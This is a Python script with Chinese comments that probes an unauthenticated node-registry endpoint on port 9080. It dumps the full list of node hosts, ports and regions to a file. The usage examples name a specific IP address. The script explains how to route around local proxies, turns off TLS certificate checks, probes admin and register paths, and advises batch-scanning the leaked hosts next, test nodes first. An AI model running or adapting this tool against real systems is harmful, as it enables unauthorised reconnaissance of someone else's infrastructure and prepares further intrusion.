#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
未授权节点注册表 API 探测 / 转存（GET :9080/nodes）

原理
  节点注册中心把全量注册表以只读 JSON 下发：version / timestamp / expires_at /
  nodes[] / signature / public_key_fingerprint。接口无任何认证，CORS 为 *。
  单条 node 含 node_id、display_name（内部命名，如 RU-AE-NSK-TW）、host、port、
  region（含 test）、status、load_percent。

前置
  1) 目标 9080/tcp 可达（同批节点常 http/https 双监听，TLS 为自签 CN=<IP>）
  2) 无需 Cookie / Authorization / Token / 特殊请求头
  3) 本机有 TUN / fake-IP / 全局代理时：用 --bind <物理网卡IP> 指定源地址，
     或确保不经代理；否则结论会被代理污染

用法
  python node_registry_unauth_dump.py 45.150.236.15
  python node_registry_unauth_dump.py 45.150.236.15 9080 --scheme http
  python node_registry_unauth_dump.py 45.150.236.15 --bind 192.168.1.233

判据（四条同时成立）
  1) HTTP 200 + content-type: application/json + access-control-allow-origin: *
  2) body 同时含 "nodes" 数组与 "signature" / "public_key_fingerprint"
  3) 对照：GET / 与随机/管理路径 404 且响应体近乎为空
     ⇒ 排除反代「统一 200」假象，证明 /nodes 是真实路由
  4) POST /nodes → 405 ⇒ 只读泄露面（不是注册写面）

失败常见原因
  - 拿到的是代理拦截页 / 连接被重置：没绕开 TUN 或平台代理，改用 --bind / --noproxy
  - 全 404：只开了明文或只开了 TLS，换 --scheme；或端口不是 9080
  - 200 但是没有 nodes 字段：落到了反代的 SPA 兜底页，看 content-type 是否是 text/html
  - 证书报错：本服务普遍自签，脚本已默认不校验（verify_mode=CERT_NONE）
"""
import argparse
import json
import socket
import ssl
import sys
import time


def raw_request(host, port, scheme, path="/nodes", method="GET", body=b"",
                bind=None, timeout=12):
    """最小化裸 socket 请求，避免 requests/urllib 的代理环境变量干扰。"""
    src = (bind, 0) if bind else None
    s = socket.create_connection((host, port), timeout=timeout, source_address=src)
    if scheme == "https":
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=host)
    req = ("%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: probe\r\n"
           "Accept: */*\r\nConnection: close\r\n" % (method, path, host))
    if body or method != "GET":
        req += "Content-Length: %d\r\n" % len(body)
    s.sendall(req.encode() + b"\r\n" + body)
    data = b""
    while True:
        try:
            chunk = s.recv(65536)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
    s.close()
    head, _, rest = data.partition(b"\r\n\r\n")
    lines = head.decode("latin1").split("\r\n")
    try:
        status = int(lines[0].split()[1])
    except Exception:
        return -1, {}, data
    hdrs = {}
    for ln in lines[1:]:
        if ":" in ln:
            k, v = ln.split(":", 1)
            hdrs[k.strip().lower()] = v.strip()
    return status, hdrs, rest


def try_both(host, port, path, bind, timeout):
    """先 https 后 http（也可用 --scheme 强制）。返回 (scheme, status, headers, body)。"""
    for scheme in ("https", "http"):
        try:
            st, hd, bd = raw_request(host, port, scheme, path, bind=bind, timeout=timeout)
            return scheme, st, hd, bd
        except Exception as e:
            sys.stderr.write("[!] %s://%s:%s%s -> %s\n" % (scheme, host, port, path, e))
    return None, -1, {}, b""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("port", nargs="?", type=int, default=9080)
    ap.add_argument("--scheme", choices=["http", "https"], default=None,
                    help="强制协议；默认 https 失败回落 http")
    ap.add_argument("--bind", default=None, help="源地址（绕开 TUN/代理必填物理网卡 IP）")
    ap.add_argument("--path", default="/nodes")
    ap.add_argument("--timeout", type=int, default=12)
    args = ap.parse_args()

    if args.scheme:
        st, hd, bd = raw_request(args.host, args.port, args.scheme, args.path,
                                 bind=args.bind, timeout=args.timeout)
        scheme = args.scheme
    else:
        scheme, st, hd, bd = try_both(args.host, args.port, args.path, args.bind, args.timeout)

    print("[*] %s://%s:%s%s -> %s  content-length=%s  ctype=%s"
          % (scheme, args.host, args.port, args.path, st,
             hd.get("content-length", "?"), hd.get("content-type", "?")))
    print("[*] access-control-allow-origin: %s" % hd.get("access-control-allow-origin", "-"))
    print("[*] cache-control: %s" % hd.get("cache-control", "-"))

    if st != 200:
        print("[-] 不是 200，判据不成立。先排查协议/端口/代理（见脚本头失败原因）。")
        return 1

    try:
        js = json.loads(bd.decode("utf-8", "replace"))
    except Exception as e:
        print("[-] body 不是 JSON（%s），可能落到反代兜底页。前 200 字节：%r" % (e, bd[:200]))
        return 1

    if "nodes" not in js:
        print("[-] JSON 里没有 nodes 字段，判据不成立。keys=%s" % list(js.keys()))
        return 1

    print("[+] 版本数据号 version=%s timestamp=%s expires_at=%s"
          % (js.get("version"), js.get("timestamp"), js.get("expires_at")))
    print("[+] public_key_fingerprint=%s  signature_len=%s"
          % (js.get("public_key_fingerprint"),
             len(js.get("signature") or [])))

    nodes = js.get("nodes") or []
    print("[+] nodes=%d" % len(nodes))
    print("%-28s %-22s %-6s %-10s %-8s %s"
          % ("display_name", "host", "port", "region", "status", "load%"))
    for n in nodes:
        print("%-28s %-22s %-6s %-10s %-8s %s"
              % (n.get("display_name", "-"), n.get("host", "-"), n.get("port", "-"),
                 n.get("region", "-"), n.get("status", "-"), n.get("load_percent", "-")))

    out = "nodes_%s.json" % args.host.replace(".", "_")
    with open(out, "w", encoding="utf-8") as f:
        json.dump(js, f, ensure_ascii=False, indent=2)
    print("[+] 原始响应已存 %s" % out)
    print("[*] 下一步：把 nodes[].host:port 批量丢进端口/服务扫描，region=test 优先。")

    # 边界判定：证明是只读泄露面而非注册写面；GET / 用于排除统一 200 假象
    for p in ("/", "/metrics", "/health", "/admin", "/register", "/rpc"):
        try:
            pst, phd, pbd = raw_request(args.host, args.port, scheme, p,
                                        bind=args.bind, timeout=args.timeout)
            print("[bound] GET %-10s -> %s (%sB)" % (p, pst, len(pbd)))
        except Exception as e:
            print("[bound] GET %-10s -> err %s" % (p, e))
    try:
        pst, phd, pbd = raw_request(args.host, args.port, scheme, args.path,
                                    method="POST", body=b"{}",
                                    bind=args.bind, timeout=args.timeout)
        print("[bound] POST %s -> %s （405 即确认只读）" % (args.path, pst))
    except Exception as e:
        print("[bound] POST %s -> err %s" % (args.path, e))

    return 0


if __name__ == "__main__":
    sys.exit(main())